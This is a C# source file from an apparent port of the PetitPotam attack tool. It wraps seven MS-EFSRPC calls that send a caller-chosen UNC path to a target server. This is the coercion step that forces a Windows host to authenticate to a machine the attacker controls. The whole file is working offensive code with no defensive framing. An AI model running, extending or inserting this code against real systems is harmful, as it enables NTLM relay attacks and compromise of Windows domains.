using System;
using System.Runtime.InteropServices;

namespace PetitPotam.CSharp
{
    /// <summary>
    /// Wrappers for the seven EFS RPC operations used by PetitPotam.
    /// Implemented via EfsRpcNdr (NdrClientCall2 + embedded format strings); no native stub DLL.
    /// </summary>
    internal static class EfsRpcClient
    {
        /// <summary>
        /// Invokes the specified EFS RPC (1-7) and returns the HRESULT/error code.
        /// Returns -1 if the native call throws (e.g. RPC failure, SEH).
        /// </summary>
        public static int Invoke(IntPtr bindingHandle, string uncPath, int apiNumber)
        {
            try
            {
                switch (apiNumber)
                {
                    case 1:
                        IntPtr ctx;
                        return EfsRpcNdr.EfsRpcOpenFileRaw(bindingHandle, out ctx, uncPath, 0);
                    case 2:
                        return EfsRpcNdr.EfsRpcEncryptFileSrv(bindingHandle, uncPath);
                    case 3:
                        return EfsRpcNdr.EfsRpcDecryptFileSrv(bindingHandle, uncPath, 0);
                    case 4:
                        IntPtr u;
                        return (int)EfsRpcNdr.EfsRpcQueryUsersOnFile(bindingHandle, uncPath, out u);
                    case 5:
                        IntPtr r;
                        return (int)EfsRpcNdr.EfsRpcQueryRecoveryAgents(bindingHandle, uncPath, out r);
                    case 6:
                        return (int)EfsRpcNdr.EfsRpcRemoveUsersFromFile(bindingHandle, uncPath, IntPtr.Zero);
                    case 7:
                        return (int)EfsRpcNdr.EfsRpcAddUsersToFile(bindingHandle, uncPath, IntPtr.Zero);
                    default:
                        throw new ArgumentOutOfRangeException("apiNumber", "Must be 1-7.");
                }
            }
            catch (SEHException)
            {
                // RPC or NDR runtime threw (e.g. server unreachable, auth failure, access violation)
                return -1;
            }
        }
    }
}
